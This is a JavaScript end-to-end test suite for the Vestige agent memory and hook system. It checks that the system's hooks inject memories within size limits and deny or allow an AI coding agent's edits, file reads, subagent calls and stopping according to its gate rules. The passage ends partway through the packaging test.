'use strict';
// REAL FULL END-TO-END 5-ORGAN NERVOUS SYSTEM TEST SUITE.
// Zero mocks, zero bypasses: executes the real `agy-bridge.cjs`, real `memory.cjs`,
// real `vestige-hook` native Rust gate, and real `vestige-mcp` Strata server across ALL 6
// Antigravity hooks (`SessionStart`, `PreInvocation`, `PreToolUse`, `PostToolUse`,
// `PostInvocation`, `Stop`) and verifies EVERY ONE of the 5 Organs live.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const PKG_ROOT = path.resolve(__dirname, '..');
const REPO_ROOT = path.resolve(PKG_ROOT, '..', '..');
const HOOKS_DIR = path.join(PKG_ROOT, 'hooks');
const LIB_DIR = path.join(PKG_ROOT, 'lib');
const SHIPPED_BRIDGE = path.join(HOOKS_DIR, 'agy-bridge.cjs');
const SHIPPED_MEMORY = path.join(HOOKS_DIR, 'memory.cjs');
const SETUP = require(path.join(LIB_DIR, 'vestige-memory-setup.js'));

function findBin(names, envVar) {
  if (process.env[envVar] && fs.existsSync(process.env[envVar])) return process.env[envVar];
  const home = process.env.USERPROFILE || process.env.HOME || os.homedir();
  const targetRoot = process.env.CARGO_TARGET_DIR;
  const primaryDirs = [
    ...(targetRoot ? [path.join(targetRoot, 'debug'), path.join(targetRoot, 'release'), path.join(targetRoot, 'bench-fast')] : []),
    path.join(REPO_ROOT, 'target', 'debug'),
    path.join(REPO_ROOT, 'target', 'release'),
    path.join(REPO_ROOT, 'target', 'bench-fast'),
  ];
  let best = null;
  let bestMtime = -1;
  for (const d of primaryDirs) {
    for (const n of names) {
      const p = path.join(d, n);
      try {
        const st = fs.statSync(p);
        if (st.isFile() && st.mtimeMs > bestMtime) {
          bestMtime = st.mtimeMs;
          best = p;
        }
      } catch {}
    }
  }
  if (best) return best;
  for (const n of names) {
    const fallback = path.join(home, '.vestige', 'bin', n);
    if (fs.existsSync(fallback)) return fallback;
  }
  return null;
}

const VESTIGE_MCP = findBin(process.platform === 'win32' ? ['vestige-mcp.exe'] : ['vestige-mcp'], 'VESTIGE_MCP_BIN');
const VESTIGE_BIN = findBin(process.platform === 'win32' ? ['vestige.exe'] : ['vestige'], 'VESTIGE_BIN');
const VESTIGE_HOOK = findBin(process.platform === 'win32' ? ['vestige-hook.exe'] : ['vestige-hook'], 'VESTIGE_HOOK_BIN');

const SANDBOX_BASE = path.join(PKG_ROOT, '.e2e-sandbox');
function makeSandboxDir(prefix) {
  fs.mkdirSync(SANDBOX_BASE, { recursive: true });
  return fs.mkdtempSync(path.join(SANDBOX_BASE, prefix));
}

function createRealHarness() {
  const root = makeSandboxDir('vestige-5organs-e2e-');
  const dataDir = path.join(root, 'store');
  const opHome = path.join(root, 'operator');
  const pluginData = path.join(root, 'plugin-data');
  const repoDir = path.join(root, 'acme-payments');
  const bridgeDir = path.join(root, 'bridge');
  const hooksCopy = path.join(bridgeDir, 'hooks');
  const libCopy = path.join(bridgeDir, 'lib');
  const txPath = path.join(root, 'transcript.jsonl');

  for (const d of [dataDir, opHome, pluginData, repoDir, hooksCopy, libCopy]) {
    fs.mkdirSync(d, { recursive: true });
  }
  fs.writeFileSync(path.join(opHome, 'mode'), 'enforce\n');
  fs.writeFileSync(txPath, '');

  // Initialize a real git repo so `causal_walk(action="fence")` and `repoPath` work end-to-end.
  fs.mkdirSync(path.join(repoDir, 'src'), { recursive: true });
  const guardedFile = path.join(repoDir, 'src', 'settlement.rs');
  fs.writeFileSync(guardedFile, 'pub fn settle_lock_order() -> u32 {\n    // CRITICAL: never invert mutex A -> B\n    42\n}\n');
  for (const args of [
    ['init'],
    ['config', 'user.email', 'test@vestige.local'],
    ['config', 'user.name', 'Vestige E2E'],
    ['add', 'src/settlement.rs'],
    ['commit', '-m', 'init settlement invariant'],
  ]) {
    const gr = spawnSync('git', ['-C', repoDir, ...args], { encoding: 'utf8', windowsHide: true });
    assert.equal(gr.status, 0, `git ${args.join(' ')} failed: ${gr.stderr}`);
  }
  fs.writeFileSync(path.join(repoDir, 'src', 'a.rs'), 'pub fn a() {}\n');
  fs.writeFileSync(path.join(repoDir, 'src', 'b.rs'), 'pub fn b() {}\n');
  fs.writeFileSync(path.join(repoDir, 'src', 'c.rs'), 'pub fn c() {}\n');
  fs.writeFileSync(path.join(repoDir, 'src', 'd.rs'), 'pub fn d() {}\n');
  for (const args of [['add', '.'], ['commit', '-m', 'add ordinary modules']]) {
    const gr = spawnSync('git', ['-C', repoDir, ...args], { encoding: 'utf8', windowsHide: true });
    assert.equal(gr.status, 0, `git ${args.join(' ')} failed: ${gr.stderr}`);
  }

  for (const f of ['memory.cjs', 'reflex.cjs', 'hard-gates.cjs', 'guard.cjs', 'stop-memory.cjs']) {
    fs.copyFileSync(path.join(HOOKS_DIR, f), path.join(hooksCopy, f));
  }
  fs.copyFileSync(path.join(LIB_DIR, 'memory-triggers.cjs'), path.join(libCopy, 'memory-triggers.cjs'));

  const triggersJson = path.join(bridgeDir, 'triggers.json');
  const { defaults } = require(path.join(LIB_DIR, 'memory-triggers.cjs'));
  fs.writeFileSync(triggersJson, JSON.stringify(defaults, null, 2));

  const memCfgPath = path.join(bridgeDir, 'memory-config.json');
  fs.writeFileSync(memCfgPath, JSON.stringify({
    version: '7.2.1',
    binary: VESTIGE_MCP,
    binaryArgs: ['--data-dir', dataDir],
    triggers: triggersJson,
    deadlineMs: 15000,
  }, null, 2));

  const bridgeCfgPath = path.join(bridgeDir, 'bridge.json');
  fs.writeFileSync(bridgeCfgPath, JSON.stringify({
    gate: 'native',
    vestigeBin: VESTIGE_BIN || VESTIGE_MCP,
    ...(VESTIGE_HOOK ? { hookBin: VESTIGE_HOOK } : {}),
    dataDir,
    memoryConfig: memCfgPath,
    hooksDir: hooksCopy,
    gateTimeoutMs: 15000,
    memoryDeadlineMs: 15000,
    reflexDeadlineMs: 12000,
    capsuleTimeoutMs: 10000,
    debug: false,
  }, null, 2));

  const envVars = {
    ...process.env,
    VESTIGE_DATA_DIR: dataDir,
    OPERATOR_HOME: opHome,
    PLUGIN_DATA: pluginData,
    VESTIGE_HTTP_ENABLED: '0',
    VESTIGE_DASHBOARD_ENABLED: 'false',
    VESTIGE_AUTOPILOT_ENABLED: '0',
  };

  function callHook(event, payload) {
    const r = spawnSync(process.execPath, [SHIPPED_BRIDGE, '--event', event, '--config', bridgeCfgPath], {
      cwd: bridgeDir,
      env: envVars,
      input: JSON.stringify(payload),
      encoding: 'utf8',
      timeout: 30000,
      windowsHide: true,
    });
    assert.equal(r.status, 0, `${event} hook exited ${r.status}: stderr=${r.stderr} stdout=${r.stdout}`);
    const out = (r.stdout || '').trim();
    return out ? JSON.parse(out) : {};
  }

  function mcpCall(toolName, args) {
    const reqs = [
      JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'e2e', version: '1.0' } } }),
      JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }),
      JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: toolName, arguments: args } }),
    ].join('\n') + '\n';
    const r = spawnSync(VESTIGE_MCP, ['--control-plane', '--data-dir', dataDir], {
      cwd: repoDir,
      env: envVars,
      input: reqs,
      encoding: 'utf8',
      timeout: 20000,
      windowsHide: true,
    });
    assert.equal(r.status, 0, `vestige-mcp ${toolName} failed: ${r.stderr}`);
    for (const line of (r.stdout || '').split(/\r?\n/).filter(Boolean)) {
      try {
        const msg = JSON.parse(line);
        if (msg.id === 2 && msg.result) {
          if (msg.result.structuredContent) return msg.result.structuredContent;
          const txt = msg.result.content?.[0]?.text || '';
          return JSON.parse(txt);
        }
      } catch {}
    }
    throw new Error(`No MCP result for ${toolName}: ${r.stdout}`);
  }

  // Seed a root architecture anchor in default scope 'user' so test repo remember() calls carry real causal lineage in scope 'user'.
  const seedAnchor = mcpCall('remember', {
    action: 'save',
    node_type: 'fact',
    content: 'Root architectural baseline for acme-payments E2E verification.',
    tags: ['acme-payments', 'baseline'],
  });
  assert.ok(seedAnchor && seedAnchor.nodeId, `seed anchor remember failed: ${JSON.stringify(seedAnchor)}`);

  return {
    root,
    dataDir,
    repoDir,
    guardedFile,
    seedAnchorId: seedAnchor.nodeId,
    txPath,
    callHook,
    mcpCall,
    cleanup: () => { try { fs.rmSync(root, { recursive: true, force: true }); } catch {} },
  };
}

test('ORGAN 1 (Senses): blocks venting/question auto-pinning, blocks person:This, admits real directives', { skip: !VESTIGE_MCP }, () => {
  const h = createRealHarness();
  try {
    const sid = `org1-${Date.now()}`;
    const memMod = require(SHIPPED_MEMORY);
    assert.equal(memMod.explicitFact('This is ALL RESEARCH i found, LETS GO!'), null, 'must never extract person:This');
    assert.equal(memMod.explicitFact('Error is happening in hook execution'), null, 'must never extract person:Error');

    h.callHook('SessionStart', { conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    const vent = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 1,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'this is why i will never succeed because the hooks were ALWAYS broken',
    });
    const ventText = vent.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(!ventText.includes('auto-saved owner directive'), `venting must never be auto-pinned: ${ventText}`);

    const realRule = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 2,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'Rule: never invert mutex A -> B inside src/settlement.rs during retry loops.',
    });
    const ruleText = realRule.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(ruleText.includes('auto-saved owner directive'), `explicit Rule must be persisted: ${ruleText}`);
  } finally {
    h.cleanup();
  }
});

test('ORGAN 2 (Working Memory): tight <=2000-char delta recall, whole records >200 chars, zero duplicate IDs, compaction recovery', { skip: !VESTIGE_MCP }, () => {
  const h = createRealHarness();
  try {
    const longInvariant = 'INVARIANT_SETTLEMENT_LOCK_ORDER_V72 in src/settlement.rs:1-4 — ' +
      'Never invert mutex A -> B in acme-payments settlement lock code because concurrent Stripe v14 retry workers deadlock under high contention; always acquire account_lock before ledger_lock and verify with cargo test settlement_deadlock_regression before merging.';
    assert.ok(longInvariant.length > 240, 'test invariant must exceed old 200-char chop');

    const saved = h.mcpCall('remember', {
      action: 'save',
      node_type: 'decision',
      content: longInvariant,
      files: ['src/settlement.rs'],
      repo_path: h.repoDir,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['pinned', 'acme-payments'],
      decision_why: {
        root_cause: 'Stripe v14 retry workers deadlocked when lock acquisition inverted.',
        invariant: 'Acquire account_lock before ledger_lock in src/settlement.rs.',
        rejected_alternatives: [{ alternative: 'Global coarse mutex', why_rejected: 'Serializes unrelated merchant settlements.' }],
        verification: 'cargo test settlement_deadlock_regression',
      },
    });
    assert.ok(saved.nodeId, `remember failed: ${JSON.stringify(saved)}`);

    // Seed noisy auto-hook prose that must NOT drown out the real decision.
    h.mcpCall('remember', {
      action: 'save',
      node_type: 'note',
      content: 'Look at the system message for acme-payments settlement.rs mutex retry noise',
      tags: ['auto-hook', 'auto-verified'],
    });

    const sid = `org2-${Date.now()}`;
    const startRes = h.callHook('SessionStart', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
    });
    const startMsg = startRes.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(startMsg.length <= 2500, `SessionStart exceeded 2500-char cap: ${startMsg.length}`);

    // Turn 1: fresh prompt pulls the whole unbroken decision (>200 chars) and stays <= 2000 chars.
    const t1 = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 5,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'Optimize settlement.rs retry latency',
    });
    const t1Msg = t1.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(t1Msg.length <= 2000, `PreInvocation exceeded 2000-char trajectory cap: ${t1Msg.length}`);
    assert.ok(
      (startMsg + '\n' + t1Msg).includes('settlement_deadlock_regression'),
      `Whole invariant (>200 chars) was truncated or missing! start=${startMsg} t1=${t1Msg}`
    );
    assert.ok(!t1Msg.includes('Look at the system message'), `auto-hook prose leaked into PreInvocation: ${t1Msg}`);

    // Turn 2 (new user prompt, same session): already-shown memory ID MUST NOT be injected a second time!
    const t2 = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 9,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'Check settlement.rs lock order again',
    });
    const t2Msg = t2.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(!t2Msg.includes(saved.nodeId), `Duplicate memory ${saved.nodeId} re-injected on Turn 2: ${t2Msg}`);

    // Pure greetings and conversational venting MUST stay 100% silent (zero unrelated memory dumps, even after edits!)
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 10,
      toolCall: { id: 'ed-quiet', name: 'edit_file', args: { Path: h.guardedFile, Target: '42', Replacement: '42' } },
    });
    const greetingRes = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 11,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'MORNING. HOWS IT GOING',
    });
    assert.deepEqual(greetingRes, {}, `Greeting must inject zero memories: ${JSON.stringify(greetingRes)}`);

    const ventingChatRes = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 12,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'you dou DIDNT fix it like i asked you too, damn i really thought you did everything you and you just LET THAT ONE SLIDE',
    });
    assert.deepEqual(ventingChatRes, {}, `Conversational venting must inject zero memories: ${JSON.stringify(ventingChatRes)}`);

    // Compaction occurs: initialNumSteps drops from 12 -> 2, clearing shownMemoryIds and re-injecting the invariant!
    const tCompact = h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 2,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'Continue optimizing settlement.rs after compaction',
    });
    const compactMsg = tCompact.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(compactMsg.length <= 2000, `Post-compaction injection exceeded cap: ${compactMsg.length}`);
    assert.ok(compactMsg.includes('INVARIANT_SETTLEMENT_LOCK_ORDER_V72'), `Compaction failed to re-hydrate dropped decision: ${compactMsg}`);
  } finally {
    h.cleanup();
  }
});

test('ORGAN 3 (Hard Reflexes — ZERO Nudges): BOOT, INTENTION, FENCE/LABILE, CURATE, READ-LOCK, CC-013, CC-014, CC-015, Stage-2 web lock', { skip: !VESTIGE_MCP }, () => {
  const h = createRealHarness();
  try {
    const sid = `org3-${Date.now()}`;
    const fileA = path.join(h.repoDir, 'src', 'a.rs');
    const fileB = path.join(h.repoDir, 'src', 'b.rs');
    const fileC = path.join(h.repoDir, 'src', 'c.rs');
    const fileD = path.join(h.repoDir, 'src', 'd.rs');

    // 1. [BOOT] Unbooted Edit MUST be hard-denied (no passive boot nudge!).
    const bootDeny = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 1,
      toolCall: { id: 't1', name: 'edit_file', args: { Path: fileA, Target: 'a()', Replacement: 'a2()' } },
    });
    assert.equal(bootDeny.decision, 'deny', `Expected [BOOT] hard deny, got: ${JSON.stringify(bootDeny)}`);
    assert.match(bootDeny.reason || '', /Hard Gate \[BOOT\]/);

    // Boot via session(action="start") unlocks editing.
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      toolCall: { id: 't2', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'session', Arguments: { action: 'start' } } },
    });

    // 2. [FENCE] Seed a pinned invariant anchored to src/settlement.rs:1-4, then attempt to edit it BEFORE causal_walk -> HARD DENY!
    const fenceSaved = h.mcpCall('remember', {
      action: 'save',
      node_type: 'decision',
      content: 'CRITICAL in src/settlement.rs:1-4 — never invert mutex order during settlement retries.',
      files: ['src/settlement.rs'],
      repo_path: h.repoDir,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['pinned', 'acme-payments'],
      decision_why: {
        root_cause: 'Retry worker lock inversion caused ABBA deadlock.',
        invariant: 'Keep lock order A -> B across settlement retries.',
        rejected_alternatives: [{ alternative: 'Drop lock during retry sleep', why_rejected: 'Allows double-settlement race.' }],
        verification: 'node nervous-system-5-organs-e2e.test.js',
      },
    });
    assert.ok(fenceSaved.nodeId, `fence remember failed: ${JSON.stringify(fenceSaved)}`);
    const fenceDeny = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 3,
      toolCall: { id: 't3', name: 'edit_file', args: { Path: h.guardedFile, Target: '42', Replacement: '43' } },
    });
    assert.equal(fenceDeny.decision, 'deny', `Expected [FENCE/LABILE] hard deny, got: ${JSON.stringify(fenceDeny)}`);
    assert.match(fenceDeny.reason || '', /FENCE\/LABILE/);

    // Inspecting via causal_walk(action="fence") unlocks src/settlement.rs!
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 4,
      toolCall: { id: 't4', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'causal_walk', Arguments: { action: 'fence', repoPath: h.repoDir, targets: ['src/settlement.rs'] } } },
    });
    const fenceAllow = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 5,
      toolCall: { id: 't5', name: 'edit_file', args: { Path: h.guardedFile, Target: '42', Replacement: '43' } },
    });
    assert.equal(fenceAllow.decision, 'allow', `Expected allow after causal_walk(fence), got: ${JSON.stringify(fenceAllow)}`);

    // 3. [INTENTION] Edit 3 files -> 4th new file MUST be hard-denied until intention is set!
    for (const [idx, f] of [[6, fileA], [7, fileB], [8, fileC]]) {
      h.callHook('PostToolUse', {
        conversationId: sid,
        workspacePaths: [h.repoDir],
        cwd: h.repoDir,
        stepIdx: idx,
        toolCall: { id: `e${idx}`, name: 'edit_file', args: { Path: f, Target: '()', Replacement: '()' } },
      });
    }
    const intentDeny = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 9,
      toolCall: { id: 'e9', name: 'edit_file', args: { Path: fileD, Target: '()', Replacement: '()' } },
    });
    assert.equal(intentDeny.decision, 'deny', `Expected [INTENTION] hard deny, got: ${JSON.stringify(intentDeny)}`);
    assert.match(intentDeny.reason || '', /Hard Gate \[INTENTION\]/);

    // Setting an intention clears [INTENTION].
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 10,
      toolCall: { id: 'int1', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'session', Arguments: { action: 'intention', params: { action: 'add', description: 'Migrate acme-payments' } } } },
    });
    const intentAllow = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 11,
      toolCall: { id: 'e11', name: 'edit_file', args: { Path: fileD, Target: '()', Replacement: '()' } },
    });
    assert.equal(intentAllow.decision, 'allow', `Expected allow after setting intention, got: ${JSON.stringify(intentAllow)}`);

    // 4. [CC-014 & CC-015] Subagent hard routing: offline research on web -> DENY; browser without Model -> OVERWRITE flash!
    const researchDeny = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 12,
      toolCall: { id: 'sub1', name: 'invoke_subagent', args: { TypeName: 'research', Role: 'Web Scout', Prompt: 'Check https://arxiv.org/abs/2501.12345 latest docs' } },
    });
    assert.equal(researchDeny.decision, 'deny', JSON.stringify(researchDeny));
    assert.match(researchDeny.reason || '', /CC-014/);

    const browserOverwrite = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 13,
      toolCall: { id: 'sub2', name: 'invoke_subagent', args: { TypeName: 'browser', Role: 'Stripe Scout', Prompt: 'Inspect Stripe v14 CLI docs' } },
    });
    assert.equal(browserOverwrite.decision, 'allow', JSON.stringify(browserOverwrite));
    assert.equal(browserOverwrite.overwrite?.Model, 'flash', JSON.stringify(browserOverwrite));

    // 4b. [CAUSAL-FIRST] 2nd blind file read in one turn without causal_walk MUST be hard-denied (recall alone does not unlock), then unlock after causal_walk!
    const fishSid = `org3-fish-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: fishSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: fishSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, lastUserInput: 'Check settlement.rs issue' });
    assert.equal(h.callHook('PreToolUse', { conversationId: fishSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 1, toolCall: { id: 'f1', name: 'read_file', args: { Path: fileA } } }).decision, 'allow');
    h.callHook('PostToolUse', {
      conversationId: fishSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      toolCall: { id: 'f-rec', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'recall', Arguments: { handle: 'settlement' } } },
    });
    const fishDeny = h.callHook('PreToolUse', { conversationId: fishSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 3, toolCall: { id: 'f2', name: 'read_file', args: { Path: fileB } } });
    assert.equal(fishDeny.decision, 'deny', `2nd blind read must be hard-denied by [CAUSAL-FIRST] even after recall: ${JSON.stringify(fishDeny)}`);
    assert.match(fishDeny.reason || '', /Hard Gate \[CAUSAL-FIRST\]/);
    h.callHook('PostToolUse', {
      conversationId: fishSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 4,
      toolCall: { id: 'f4', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'causal_walk', Arguments: { from_handle: 'src/settlement.rs' } } },
    });
    assert.equal(h.callHook('PreToolUse', { conversationId: fishSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 5, toolCall: { id: 'f5', name: 'read_file', args: { Path: fileC } } }).decision, 'allow');

    // 5. [READ BYPASS CLOSED + CC-013 + Stage 1/2 Anti-Spiral]
    // Simulate failing CLI command with invalid flag -> Read MUST be hard-denied (no bypass!), and retrying CLI without --help MUST be hard-denied!
    const failSid = `org3-spiral-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: failSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PostToolUse', {
      conversationId: failSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 1,
      error: 'error: unrecognized arguments: --stripe-v14-strict',
      toolCall: { id: 'cmd1', name: 'run_command', args: { CommandLine: 'stripe-cli deploy --stripe-v14-strict' } },
    });
    // Second consecutive failure advances Stage 1 (even on read_file!)
    h.callHook('PostToolUse', {
      conversationId: failSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      error: 'error: unrecognized arguments: --stripe-v14-strict',
      toolCall: { id: 'cmd2', name: 'run_command', args: { CommandLine: 'stripe-cli deploy --stripe-v14-strict' } },
    });
    const readBlocked = h.callHook('PreToolUse', {
      conversationId: failSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 3,
      toolCall: { id: 'rd1', name: 'read_file', args: { Path: fileA } },
    });
    assert.equal(readBlocked.decision, 'deny', `Read bypass was NOT closed during active Anti-Spiral lock: ${JSON.stringify(readBlocked)}`);
    assert.match(readBlocked.reason || '', /Anti-Spiral \[Stage 1\]/);

    // Causal walk returns 0 hits -> auto-escalates to Stage 2!
    fs.writeFileSync(h.txPath, JSON.stringify({ step_index: 4, type: 'GENERIC', content: '{"causes":[]}' }) + '\n');
    h.callHook('PostToolUse', {
      conversationId: failSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      stepIdx: 4,
      toolCall: { id: 'cw1', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'causal_walk', Arguments: { action: 'walk', from_handle: 'stripe-cli' } } },
    });
    const stage2Deny = h.callHook('PreToolUse', {
      conversationId: failSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 5,
      toolCall: { id: 'cmd3', name: 'run_command', args: { CommandLine: 'stripe-cli deploy --guess2' } },
    });
    assert.equal(stage2Deny.decision, 'deny', JSON.stringify(stage2Deny));
    assert.match(stage2Deny.reason || '', /CC-013|Anti-Spiral \[Stage 2\]/);
  } finally {
    h.cleanup();
  }
});

test('ORGAN 4 (Closed Learning Loop): Stop blocks unanchored edits (no fake autoSaveAtStop), unlocks after real remember(...)', { skip: !VESTIGE_MCP }, () => {
  const h = createRealHarness();
  try {
    const sid = `org4-${Date.now()}`;
    const fileA = path.join(h.repoDir, 'src', 'a.rs');
    h.callHook('SessionStart', { conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 1,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'Update src/a.rs',
    });
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      toolCall: { id: 'ed1', name: 'edit_file', args: { Path: fileA, Target: 'a()', Replacement: 'a_v2()' } },
    });

    // Stop MUST return { decision: "continue" } blocking termination until real remember(...) runs!
    const stopBlocked = h.callHook('Stop', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      terminationReason: 'NO_TOOL_CALL',
      continuationActive: false,
      lastUserInput: 'Update src/a.rs',
      lastAssistantMessage: 'Decision: updated src/a.rs cleanly.',
    });
    assert.equal(stopBlocked.decision, 'continue', `Stop must block unanchored edits without fake auto-save: ${JSON.stringify(stopBlocked)}`);
    assert.match(stopBlocked.reason || '', /remember\(\.\.\.\)/);

    // Real remember(...) settles the edit receipt.
    const saved = h.mcpCall('remember', {
      action: 'save',
      node_type: 'decision',
      content: 'Updated src/a.rs:1 to a_v2 cleanly and verified',
      files: ['src/a.rs'],
      repo_path: h.repoDir,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['acme-payments', 'refactor'],
      decision_why: {
        root_cause: 'Legacy entrypoint a() lacked versioned symbol separation.',
        invariant: 'Export a_v2() from src/a.rs for v2 callers.',
        rejected_alternatives: [{ alternative: 'In-place breaking signature change', why_rejected: 'Breaks v1 callers.' }],
        verification: 'node nervous-system-5-organs-e2e.test.js',
      },
    });
    assert.ok(saved.nodeId, `organ 4 remember failed: ${JSON.stringify(saved)}`);
    fs.writeFileSync(h.txPath, JSON.stringify({ step_index: 3, type: 'GENERIC', content: JSON.stringify({ nodeId: saved.nodeId, success: true }) }) + '\n');
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      stepIdx: 3,
      toolCall: { id: 'rem1', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'remember', Arguments: { action: 'save', files: ['src/a.rs'], content: 'Updated src/a.rs to a_v2 cleanly' } } },
    });

    // Stop now allows clean termination!
    const stopClean = h.callHook('Stop', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      terminationReason: 'NO_TOOL_CALL',
      continuationActive: true,
      lastUserInput: 'Update src/a.rs',
      lastAssistantMessage: 'Done and anchored.',
    });
    assert.notEqual(stopClean.decision, 'continue', `Stop should allow termination after real remember: ${JSON.stringify(stopClean)}`);

    // PostInvocation runs cleanly without errors
    const postInv = h.callHook('PostInvocation', {
      conversationId: sid,
      invocationNum: 1,
      initialNumSteps: 4,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
    });
    assert.equal(typeof postInv, 'object');
  } finally {
    h.cleanup();
  }
});

test('ORGAN 5 (Universal Antigravity Plugin Packaging): plan() + apply() installs complete spec-compliant plugin bundle and installed hooks execute live', { skip: !VESTIGE_MCP }, () => {
  const fakeHome = makeSandboxDir('vestige-agy-pkg-');
  try {
    fs.mkdirSync(path.join(fakeHome, '.gemini', 'config'), { recursive: true });
    const p = SETUP.plan({ home: fakeHome, bin: VESTIGE_MCP, guard: true, env: { ...process.env, VESTIGE_DATA_DIR: path.join(fakeHome, '.vestige', 'store') } });
    assert.ok(!p.missing, 'binary should resolve');
    const res = SETUP.apply(p);
    assert.ok(res.written > 0, 'expected plugin files written');
    fs.mkdirSync(path.join(fakeHome, '.operator'), { recursive: true });
    fs.writeFileSync(path.join(fakeHome, '.operator', 'mode'), 'enforce\n');

